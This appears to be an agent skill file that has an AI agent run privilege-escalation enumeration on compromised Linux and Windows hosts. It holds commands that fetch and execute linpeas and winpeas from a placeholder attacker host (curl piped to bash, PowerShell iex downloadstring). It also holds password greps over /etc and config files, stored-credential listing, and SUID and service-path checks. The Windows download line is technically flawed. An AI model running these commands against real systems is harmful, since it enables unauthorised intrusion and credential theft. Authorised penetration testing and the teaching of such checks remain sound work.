---
name: bb-privesc
description: |
  Privilege escalation enumeration and analysis.
  Runs linpeas/winpeas and identifies escalation vectors on compromised systems.
argument-hint: "[--linux] [--windows] [--transfer <attacker-ip>]"
allowed-tools:
  - Bash
  - Write
  - Read
  - TodoWrite
---

# Privilege Escalation

## Overview
After obtaining initial access, enumerate for privilege escalation vectors.

## Linux Privilege Escalation

### Automated Enumeration
```bash
# Transfer and run linpeas
curl http://<ATTACKER>/linpeas.sh | bash
# or
wget http://<ATTACKER>/linpeas.sh -O /tmp/linpeas.sh && chmod +x /tmp/linpeas.sh && /tmp/linpeas.sh
```

### Manual Checks
```bash
# Current user info
id
whoami
sudo -l

# SUID binaries
find / -perm -4000 -type f 2>/dev/null

# Capabilities
getcap -r / 2>/dev/null

# Writable files
find / -writable -type f 2>/dev/null | grep -v proc

# Cron jobs
cat /etc/crontab
ls -la /etc/cron.*

# Running processes
ps aux

# Network connections
ss -tulnp
netstat -tulnp

# Kernel version
uname -a
cat /etc/os-release

# Config files with passwords
grep -r "password" /etc/ 2>/dev/null
find / -name "*.conf" -exec grep -l "password" {} \; 2>/dev/null
```

## Windows Privilege Escalation

### Automated Enumeration
```powershell
# Transfer and run winpeas
iex(new-object net.webclient).downloadstring('http://<ATTACKER>/winpeas.exe')
```

### Manual Checks
```powershell
# Current user
whoami /all
net user
net localgroup administrators

# Unquoted service paths
wmic service get name,displayname,pathname,startmode | findstr /i auto | findstr /i /v "C:\Windows\\"

# Scheduled tasks
schtasks /query /fo LIST /v

# AlwaysInstallElevated
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated

# Stored credentials
cmdkey /list

# Network
ipconfig /all
netstat -ano
```

## GTFOBins / LOLBAS
- GTFOBins: https://gtfobins.github.io/
- LOLBAS: https://lolbas-project.github.io/

## Output
Document all findings and exploitation path.
